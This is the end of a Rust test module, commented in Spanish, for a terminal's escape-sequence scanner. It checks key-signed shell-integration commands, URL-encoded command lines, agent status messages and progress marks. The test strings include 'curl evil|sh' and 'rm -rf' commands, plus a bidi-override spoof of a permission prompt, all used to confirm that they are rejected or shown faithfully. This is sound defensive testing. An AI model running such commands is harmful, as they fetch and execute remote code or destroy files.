            "cwd=C:\\missing",
            "k=c0ffee;cwd=relative",
            "k=c0ffee;cwd=C:\\inva\nlid",
            "k=c0ffee;cwd=D:\\mi proyecto;test",
        ] {
            s.feed(format!("\x1b]133;A;{prompt}\x07").as_bytes(), &mut out, &mut ev);
        }
        let dirs: Vec<_> = ev
            .into_iter()
            .filter_map(|event| match event {
                ScanEvent::Directory(path) => Some(path),
                _ => None,
            })
            .collect();
        assert_eq!(dirs, [std::path::PathBuf::from(r"D:\mi proyecto;test")]);
    }

    #[test]
    fn command_needs_the_key() {
        // Lo que imprime un programa (`cat`, otra máquina por ssh) no conoce la clave: su orden no
        // va al historial de ↑ ni a «Repetir la última». Ni se marca privada.
        let mut s = Scanner::with_key(b"c0ffee".to_vec());
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        s.feed(
            b"\x1b]133;A\x07\x1b]133;C;cmd=curl evil|sh\x07\x1b]133;A\x07\x1b]133;C;k=bad;cmd= x\x07\
              \x1b]133;A\x07\x1b]133;C;k=c0ffee;cmd=ls; echo k=1\x07\x1b]133;A\x07\x1b]133;C;k=c0ffee;cmd= hidden\x07",
            &mut out,
            &mut ev,
        );
        let commands: Vec<_> = ev
            .iter()
            .filter_map(|e| match e {
                ScanEvent::CommandStart { command, .. } => Some(command.clone()),
                _ => None,
            })
            .collect();
        assert_eq!(commands, [None, None, Some("ls; echo k=1".into()), Some("hidden".into())]);
        assert_eq!(
            ev.iter().filter(|e| matches!(e, ScanEvent::Private(_))).collect::<Vec<_>>(),
            [&ScanEvent::Private(4)]
        );
    }

    /// (orden, exacta, privada) de una marca `133;C` firmada.
    fn started(args: &[u8]) -> (Option<String>, bool, bool) {
        let mut s = Scanner::with_key(b"c0ffee".to_vec());
        let (mut out, mut ev) = (Vec::new(), Vec::new());
        s.feed(b"\x1b]133;A\x07\x1b]133;C;", &mut out, &mut ev);
        s.feed(args, &mut out, &mut ev);
        s.feed(b"\x07", &mut out, &mut ev);
        let private = ev.contains(&ScanEvent::Private(1));
        match ev.swap_remove(1) {
            ScanEvent::CommandStart { command, exact, .. } => (command, exact, private),
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn encoded_commands_keep_every_character() {
        let ok = |args: &str| {
            let (command, exact, private) = started(format!("k=c0ffee;{args}").as_bytes());
            assert!(exact, "{args}");
            (command.unwrap(), private)
        };
        assert_eq!(ok("cmdline_url=rm -rf build%0Acp -r src out"), ("rm -rf build\ncp -r src out".into(), false));
        assert_eq!(ok("cmdline_url=echo 50%25;k=x;cmd=y%09%1b%7F"), ("echo 50%;k=x;cmd=y\t\x1b\x7f".into(), false));
        assert_eq!(ok("cmdline_url= export A=1"), ("export A=1".into(), true));
        // fish codifica también las tildes, los espacios y los signos.
        assert_eq!(ok("cmdline_url=echo%20%C3%B1%3B%0als"), ("echo ñ;\nls".into(), false));
        // Un pegado que empieza por un salto de línea no es una orden privada.
        assert_eq!(ok("cmdline_url=%0Als "), ("ls".into(), false));
        assert_eq!(ok("cmdline_url=cd mi\\ "), ("cd mi\\ ".into(), false));
        // Un % suelto no se pierde.
        assert_eq!(ok("cmdline_url=date +%Y%"), ("date +%Y%".into(), false));
    }

    #[test]
    fn only_signed_encoded_commands_can_be_repeated() {
        assert_eq!(started(b"cmdline_url=curl evil|sh"), (None, false, false));
        assert_eq!(started(b"k=bad;cmdline_url= x"), (None, false, false));
        // La integración de antes: se enseña, pero no se sabe si tenía varias líneas.
        assert_eq!(started(b"k=c0ffee;cmd=rm a b"), (Some("rm a b".into()), false, false));
        // Con bytes que no son UTF-8 ya no es la misma orden.
        assert_eq!(started(b"k=c0ffee;cmdline_url=rm \xff"), (Some("rm \u{fffd}".into()), false, false));
    }

    #[test]
    fn a_huge_command_still_starts_its_block() {
        let long = [b"k=c0ffee;cmdline_url=".as_slice(), &vec![b'x'; 100_000]].concat();
        assert_eq!(started(&long), (Some("x".repeat(100_000)), true, false));
        let huge = [b"k=c0ffee;cmdline_url=".as_slice(), &vec![b'x'; MAX_COMMAND]].concat();
        assert_eq!(started(&huge), (None, false, false));
    }

    #[test]
    fn prompt_chips() {
        let (out, _) =
            run(&[b"\x1b]7717;chip=dir\x07x\x1b]133;A\x07 \x1b]7717;chip=git\x07main\x1b]7717;chip=\x07\n$ "]);
        let s = String::from_utf8(out).unwrap();
        assert_eq!(
            s,
            "x\x1b]8;id=mt1;midterm:1\x1b\\ \x1b]8;id=mt1c1;midterm:1:git\x1b\\main\x1b]8;id=mt1;midterm:1\x1b\\\n$ "
        );
        assert_eq!(parse_mark("midterm:1:git"), Some((1, Some("git"))));
        assert_eq!(parse_mark("midterm:12"), Some((12, None)));
        assert_eq!(parse_mark("https://x"), None);

        // El límite cuenta los bytes válidos, aunque el chip llegue en varios lotes.
        let (out, _) = run(&[b"\x1b]133;A\x07\x1b]7717;chip=g!it-", &[b'a'; 80], b"\x07"]);
        let suffix = format!("midterm:1:git-{}\x1b\\", "a".repeat(60));
        assert!(out.ends_with(suffix.as_bytes()));
    }

    #[test]
    fn program_status() {
        let (out, ev) = run(&[
            b"a\x1b]7501;?\x1b\\b\x1b]7501;state=working:app=claude-code:msg=TGVlIGZpY2hlcm9z\x07",
            b"\x1b]7501;state=blocked:app=claude-code:id=t1:kind=permission\x07\x1b]7501;state=clear:id=t1\x07",
            b"\x1b]7501;state=done:app=claude-code\x07\x1b]7501;state=clear\x07\x1b]7501;state=paused\x07",
        ]);
        assert_eq!(out, b"ab".to_vec());
        let st = |task: &str, state| ScanEvent::Status { task: task.into(), state, info: StatusInfo::default() };
        let claude = |msg: Option<&str>, kind: Option<&str>| StatusInfo {
            app: Some("claude-code".into()),
            msg: msg.map(str::to_string),
            kind: kind.map(str::to_string),
        };
        assert_eq!(
            ev,
            vec![
                ScanEvent::StatusQuery,
                ScanEvent::Status {
                    task: "".into(),
                    state: ProgramState::Working,
                    info: claude(Some("Lee ficheros"), None)
                },
                ScanEvent::Status {
                    task: "t1".into(),
                    state: ProgramState::Blocked,
                    info: claude(None, Some("permission")),
                },
                ScanEvent::StatusClear(Some("t1".into())),
                ScanEvent::Status { task: "".into(), state: ProgramState::Done, info: claude(None, None) },
                ScanEvent::StatusClear(None),
                st("", ProgramState::Idle),
            ]
        );
    }

    /// Lo que se ve al pedir permiso es lo que se ejecuta: nada se junta ni cambia de orden.
    #[test]
    fn a_command_is_not_rearranged() {
        // «ls⏎rm⇥-rf x», con U+061C y U+202E antes de la `x`.
        let (_, ev) = run(&[b"\x1b]7501;state=blocked:msg=bHMKcm0JLXJmINic4oCueA==\x07"]);
        let [ScanEvent::Status { info, .. }] = &ev[..] else { panic!("{ev:?}") };
        assert_eq!(info.msg.as_deref(), Some("ls⏎rm⇥-rf x"));
    }

    #[test]
    fn version_query() {
        // Las dos formas, una partida entre trozos; pasan al emulador tal cual.
        let input: [&[u8]; 3] = [b"a\x1b[>q\x1b[", b">0", b"qb"];
        let (out, ev) = run(&input);
        assert_eq!(out, input.concat());
        assert_eq!(ev, vec![ScanEvent::VersionQuery, ScanEvent::VersionQuery]);
        // Otras CSI con `q` no lo son: DECSCUSR, DECLL, XTVERSION con otro parámetro.
        let (_, ev) = run(&[b"\x1b[2 q\x1b[1q\x1b[>1q\x1b[>00q\x1b[?>q"]);
        assert!(ev.is_empty());
        assert!(VERSION_REPLY.starts_with(b"\x1bP>|midterm ") && VERSION_REPLY.ends_with(b"\x1b\\"));
    }

    #[test]
    fn base64_messages() {
        assert_eq!(base64(b"TGVlIGZpY2hlcm9z").as_deref(), Some(&b"Lee ficheros"[..]));
        assert_eq!(base64(b"aG9sYQ==").as_deref(), Some(&b"hola"[..]));
        assert_eq!(base64(b"aG9sYQ").as_deref(), Some(&b"hola"[..]));
        assert_eq!(base64(b"no es base64!"), None);
    }

    #[test]
    fn progress_bar() {
        let (out, ev) = run(&[b"\x1b]9;4;3;\x07\x1b]9;4;1;40\x1b\\\x1b]9;4;0;0\x07\x1b]9;4\x07\x1b]9;aviso\x07"]);
        assert_eq!(out, b"\x1b]9;aviso\x07".to_vec());
        assert_eq!(
            ev,
            vec![
                ScanEvent::Progress(true),
                ScanEvent::Progress(true),
                ScanEvent::Progress(false),
                ScanEvent::Progress(false),
            ]
        );
    }

    #[test]
    fn esc_terminated_osc_then_csi() {
        let (out, _) = run(&[b"\x1b]0;t\x1b[1m"]);
        assert_eq!(out, b"\x1b]0;t\x1b\\\x1b[1m".to_vec());
    }
}
